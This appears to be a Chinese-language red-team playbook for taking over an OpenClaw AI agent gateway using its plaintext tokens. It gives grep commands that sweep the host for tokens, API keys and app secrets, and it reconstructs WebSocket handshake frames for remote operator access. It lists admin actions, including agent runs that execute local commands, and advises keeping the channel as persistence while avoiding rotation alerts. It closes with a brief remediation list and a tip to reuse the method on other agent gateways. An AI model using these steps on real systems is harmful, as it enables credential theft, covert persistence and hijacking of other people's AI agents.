# OpenClaw 网关凭据明文落盘 → operator 身份接管控制面

> 适用：已拿到目标主机（Linux，常见为云 ECS）任意读权限，发现 `~/.openclaw/` 目录。
> 实测版本 2026.6.9。凭据值一律脱敏为 `<REDACTED>`。

## 1. 落盘位置与文件结构

| 路径 | 内容 | 敏感度 |
|---|---|---|
| `~/.openclaw/openclaw.json` | `gateway.mode / gateway.auth.{mode,token} / gateway.port / gateway.bind`，以及模型 provider key、IM 渠道（飞书等）appId/appSecret | 高（全网关共享 token） |
| `~/.openclaw/devices/paired.json` | 已配对设备清单：`deviceId`、`platform`、`client`、`role`、`scopes[]`、`tokens.<scope>.token` | 高（长期设备 token，常含 `operator.admin`） |
| `~/.openclaw/*.bak*` | 配置备份，同样含明文 | 高 |

典型内容（脱敏）：

```json
// openclaw.json
"gateway": {
  "mode": "local",
  "auth": { "mode": "token", "token": "<REDACTED_32B_HEX>" },
  "port": 18789,
  "bind": "lan"
}
```

```json
// devices/paired.json（一条设备）
{
  "deviceId": "<uuid>",
  "platform": "Win32",                  // 或 linux
  "client": "openclaw-control-ui",      // 或 cli
  "role": "operator",
  "scopes": ["operator.admin","operator.read","operator.write",
             "operator.approvals","operator.pairing"],
  "tokens": { "operator": { "token": "<REDACTED>" } }
}
```

要点：`gateway.auth.token` 是**全网关共享**的静态 token，没有过期时间；设备 token 是**长期**的，`operator.admin` 直接等价于管理员。

## 2. 前置条件

- 对目标主机有任意文件读权限（root、或可读 `~/.openclaw` 的服务账号、或目录遍历/备份/镜像导出）。
- 主机上运行 `openclaw` gateway（默认 18789，`bind=lan` 时绑 `0.0.0.0`）。
- 不需要：shell 写权限、root 以外的特殊能力、任何账号密码。

## 3. 判存在（主机侧 + 平台侧，两条独立判据）

```bash
# 主机侧
ss -lntp | grep 18789
# LISTEN 0 511 0.0.0.0:18789 users:(("openclaw",pid=<pid>))

# 平台侧（不经过 webshell，验证控制面是否对公网暴露）
curl -sS -m 5 -D- -o /dev/null http://<IP>:18789/
#   200, Content-Type: text/html, 正文含 <title>OpenClaw Control</title>
curl -sS -m 5 http://<IP>:18789/health
#   200 {"ok":true,"status":"live"}      ← /health 无鉴权
```

`ss` 显示 `0.0.0.0:` 而配置写 `bind=lan` → 全网卡绑定，公网可直达控制面（与"本地网关"的直觉相反）。

## 4. 取凭据（只读，不改状态）

```bash
ls -la ~/.openclaw ~/.openclaw/devices
jq '.gateway' ~/.openclaw/openclaw.json
jq '.' ~/.openclaw/devices/paired.json

# 一把梭：把该目录下所有像凭据的字段捞出来
grep -oE '"(token|apiKey|api_key|appSecret|appId|secret)"\s*:\s*"[^"]+"' -r ~/.openclaw/ | sort -u
```

判读：

- `gateway.auth.mode == "token"` 且 token 为定长 hex 串 → 共享静态 token。
- `devices/paired.json` 中 `scopes` 含 `operator.admin` / `operator.approvals` / `operator.pairing` → 该设备 token 可管理设备、审批、再配对，权限最高。
- 同文件里 `channels.<im>.tools`（如 `{doc:true,drive:true,bitable:true}`）表示该 IM 应用具备对应云文档/云盘/多维表 API 权限 → 横向面。

## 5. 零风险本地验证（先做这一步）

在主机上以能读该目录的身份执行：

```bash
openclaw status
# Gateway local · ws://127.0.0.1:18789 (local loopback) · reachable <N>ms · auth token · app 2026.6.9
```

出现 `reachable` + `auth token` 即证明落盘 token 是**有效凭据**，且 CLI 已用它完成过一次认证。

```bash
openclaw devices list
openclaw nodes list --json      # {"pending":[],"paired":[]} = 当前无已配对执行节点
openclaw --help                 # 枚举可用能力面
```

能力面（`--help` 可见）：

- `devices list / approve / rotate / revoke` —— 设备与 token 管理
- `sessions list / tail / export-trajectory` —— 读会话记录
- `message send / read` —— 以 bot 身份收发消息
- `agent` —— 经网关跑一轮 agent，`tools.profile=coding` 时具备本机文件/命令能力
- `cron`、`nodes invoke`

## 6. 远程 WS 复现（协议，用于无 shell 时的纯远程利用）

帧格式按目标机 `/usr/local/lib/node_modules/openclaw/dist/client-*.js` 还原：

1. 客户端连 `ws://<IP>:18789/`（明文远程时客户端需 `OPENCLAW_ALLOW_INSECURE_PRIVATE_WS=1`，服务端不限制）。
2. 服务端先推：

```json
{"type":"event","event":"connect.challenge","payload":{"nonce":"<nonce>"}}
```

3. 客户端回 connect 请求（`auth.token` 填 gateway token 或设备 token）：

```json
{"type":"req","id":"<uuid>","method":"connect","params":{
  "minProtocol":4,"maxProtocol":4,
  "client":{"name":"cli","version":"2026.6.9","platform":"linux"},
  "auth":{"token":"<REDACTED>"},
  "role":"operator",
  "scopes":["operator.admin","operator.read","operator.write"],
  "device":{"id":"<uuid>","platform":"linux"}
}}
```

4. 收到 hello（`type:"res"` 且 `ok:true`）后即可发 operator RPC：

```json
{"type":"req","id":"<uuid>","method":"sessions.list","params":{}}
{"type":"req","id":"<uuid>","method":"devices.list","params":{}}
{"type":"req","id":"<uuid>","method":"message.send","params":{...}}
{"type":"req","id":"<uuid>","method":"cron.list","params":{}}
```

> **实投状态（诚实标注）**：本轮已坐实「凭据明文落盘 + 本地认证成功 + 公网控制面可达」，但公网 WS connect 这一步在预算内**未完成**。若 connect 报 `missing token` / `invalid token`，说明共享 token 仅对回环生效，需换 `paired.json` 中的设备 token 并补齐 `device` 字段/签名后重试。

## 7. 判据汇总

| 观察 | 结论 |
|---|---|
| `openclaw status` → `reachable` + `auth token` | 落盘 token 有效，已在本地完成认证 |
| WS 收到 hello（res ok） | 远程接管成立 |
| WS 回 error `missing/invalid token` | 共享 token 不适用于远程，改设备 token + device 字段 |
| `curl :18789/health` → `{"ok":true}` | 控制面存在且无鉴权探测面 |
| `nodes list` → `paired:[]` | 暂无执行节点，能力面仅限网关自身（agent/sessions/message） |

## 8. 影响

- `operator.admin` = 管理设备、签发/吊销 token、读全部会话记录、以 bot 身份操作 IM 的文档/云盘/多维表、触发 `agent`（`tools.profile=coding` 时可执行本机命令与文件操作）。
- 关键在于**不依赖 webshell**：webshell 被清除后，这条通道只要 token 未轮换就仍然可用，属于持久化的第二控制通道。
- 同目录泄露的第三方凭据（模型 provider API key、IM appSecret）可单独横向到模型账户与云文档，收益可能高于网关本身。

## 9. 修复要点（供报告引用）

1. `openclaw devices revoke/rotate` 轮换 gateway token 与全部设备 token，撤销未知设备。
2. `gateway.bind` 改 `loopback`，安全组关闭 18789 入站；远程访问走 SSH 隧道/Tailscale。
3. 配置文件改用 SecretRef/密钥管理，清理 `*.bak*` 中的明文。
4. 轮换同文件内的模型 API Key 与 IM appSecret，并收紧 IM 应用权限范围。

## 10. 复用提示

- 其它 AI agent / 本地助手网关（同形态：`~/.<product>/` + 明文 token + 回环端口）可套用同一套判据：**先 `ss -lntp` 找非标准监听 → `curl /health` 判无鉴权 → 翻 home 目录下的 json/paired 清单**。
- 只读，不做写操作；token 只在本地 `status` 验证一次，避免触发轮换告警。
